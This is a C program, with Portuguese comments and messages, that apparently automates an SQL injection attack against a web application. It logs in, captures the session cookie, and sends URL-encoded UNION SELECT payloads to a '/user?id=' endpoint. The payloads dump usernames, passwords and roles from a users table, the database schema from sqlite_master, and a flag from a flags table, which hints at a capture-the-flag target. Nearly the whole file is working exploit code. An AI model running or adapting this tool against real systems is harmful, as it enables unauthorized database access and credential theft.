#include <winsock2.h>
#include "sql_injection.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "ws2_32.lib")

#define BUFFER_SIZE 8192

char TARGET_IP[64];
int TARGET_PORT;
char SESSION_COOKIE[256] = "";

const char *payloads[] = {
    "-1 UNION SELECT id,username,password,role FROM users",
    "-1 UNION SELECT 1,name,sql,4 FROM sqlite_master",
    "-1 UNION SELECT 1,flag,3,4 FROM flags",
    NULL
};

void url_encode_char(char c, char *out) {
    if ((c >= 'A' && c <= 'Z') ||
        (c >= 'a' && c <= 'z') ||
        (c >= '0' && c <= '9') ||
        c == '-' || c == '_' || c == '.' || c == '~') {
        out[0] = c;
        out[1] = '\0';
    } else {
        sprintf(out, "%%%02X", (unsigned char)c);
    }
}

void url_encode(const char *input, char *output) {
    int i = 0, j = 0;
    char temp[4];
    while (input[i]) {
        url_encode_char(input[i], temp);
        strcpy(output + j, temp);
        j += strlen(temp);
        i++;
    }
    output[j] = '\0';
}

SOCKET conectar(void) {
    SOCKET sock;
    struct sockaddr_in server_addr;

    sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET) return INVALID_SOCKET;

    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port = htons(TARGET_PORT);
    server_addr.sin_addr.s_addr = inet_addr(TARGET_IP);

    if (connect(sock, (struct sockaddr *)&server_addr, sizeof(server_addr)) == SOCKET_ERROR) {
        closesocket(sock);
        return INVALID_SOCKET;
    }
    return sock;
}

int fazer_get(const char *caminho, char *response, size_t resp_size) {
    SOCKET sock = conectar();
    if (sock == INVALID_SOCKET) return -1;

    char buffer[BUFFER_SIZE];

    if (strlen(SESSION_COOKIE) > 0) {
        snprintf(buffer, sizeof(buffer),
                 "GET %s HTTP/1.1\r\n"
                 "Host: %s:%d\r\n"
                 "Cookie: session=%s\r\n"
                 "Connection: close\r\n"
                 "\r\n",
                 caminho, TARGET_IP, TARGET_PORT, SESSION_COOKIE);
    } else {
        snprintf(buffer, sizeof(buffer),
                 "GET %s HTTP/1.1\r\n"
                 "Host: %s:%d\r\n"
                 "Connection: close\r\n"
                 "\r\n",
                 caminho, TARGET_IP, TARGET_PORT);
    }

    if (send(sock, buffer, strlen(buffer), 0) <= 0) {
        closesocket(sock);
        return -1;
    }

    memset(response, 0, resp_size);
    int total = 0;
    int recebidos;

    while (total < (int)resp_size - 1 &&
           (recebidos = recv(sock, response + total, (int)(resp_size - 1 - total), 0)) > 0) {
        total += recebidos;
    }
    response[total] = '\0';

    closesocket(sock);
    return 0;
}

int extrair_cookie(const char *response) {
    const char *inicio = strstr(response, "Set-Cookie: session=");
    if (inicio == NULL) return 0;

    inicio += strlen("Set-Cookie: session=");

    const char *fim = strchr(inicio, ';');
    if (fim == NULL) fim = strstr(inicio, "\r\n");
    if (fim == NULL) return 0;

    size_t tamanho = fim - inicio;
    if (tamanho >= sizeof(SESSION_COOKIE)) tamanho = sizeof(SESSION_COOKIE) - 1;

    strncpy(SESSION_COOKIE, inicio, tamanho);
    SESSION_COOKIE[tamanho] = '\0';
    return 1;
}

int fazer_login(char LOGIN_USER[50], char LOGIN_PASS[200]) {
    char caminho[256];
    char response[BUFFER_SIZE];

    snprintf(caminho, sizeof(caminho), "/login?username=%s&password=%s",
             LOGIN_USER, LOGIN_PASS);

    if (fazer_get(caminho, response, sizeof(response)) != 0) {
        printf("[!] Erro ao tentar logar.\n");
        return 0;
    }

    if (!extrair_cookie(response)) {
        printf("[!] Login falhou ou nao recebeu cookie de sessao.\n");
        printf("    Confira se o usuario/senha em LOGIN_USER/LOGIN_PASS estao certos.\n");
        return 0;
    }

    printf("[*] Login OK. Cookie de sessao obtido: %s\n", SESSION_COOKIE);
    return 1;
}

const char *extrair_corpo(const char *response) {
    const char *corpo = strstr(response, "\r\n\r\n");
    return corpo ? corpo + 4 : response;
}

int payload_funcionou(const char *corpo) {
    if (strstr(corpo, "Erro SQL") != NULL) return 0;
    if (strstr(corpo, "<tr><td>") == NULL) return 0;
    return 1;
}

void extrair_linha_dado(const char *corpo, char *saida, size_t tamanho) {
    const char *inicio = strstr(corpo, "<tr><td>");
    if (inicio == NULL) {
        saida[0] = '\0';
        return;
    }
    const char *fim = strstr(inicio, "</tr>");
    size_t len = fim ? (size_t)(fim - inicio) + 5 : strlen(inicio);
    if (len >= tamanho) len = tamanho - 1;

    strncpy(saida, inicio, len);
    saida[len] = '\0';
}

int exe_sql_injection(char ip[64], int porta, char usuario[64], char senha[300]) {
    strcpy(TARGET_IP, ip);
    TARGET_PORT = porta;

    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        printf("[!] Erro ao inicializar Winsock.\n");
        return 1;
    }

    printf("[*] Conectando a %s:%d\n", TARGET_IP, TARGET_PORT);

    if (!fazer_login(usuario, senha)) {
        WSACleanup();
        return 1;
    }

    printf("[*] Explorando SQL injection em /user?id= para extrair dados...\n\n");

    for (int i = 0; payloads[i] != NULL; i++) {
        char encoded[512];
        char caminho[700];
        char response[BUFFER_SIZE];

        url_encode(payloads[i], encoded);
        snprintf(caminho, sizeof(caminho), "/user?id=%s", encoded);

        if (fazer_get(caminho, response, sizeof(response)) == 0) {
            const char *corpo = extrair_corpo(response);

            if (payload_funcionou(corpo)) {
                char linha[500];
                extrair_linha_dado(corpo, linha, sizeof(linha));

                printf("[+] SUCESSO! Payload: %s\n", payloads[i]);
            }
        } else {
            printf("[!] Erro ao enviar/receber a requisicao para o payload: %s\n\n", payloads[i]);
        }
    }

    WSACleanup();
    return 0;
}
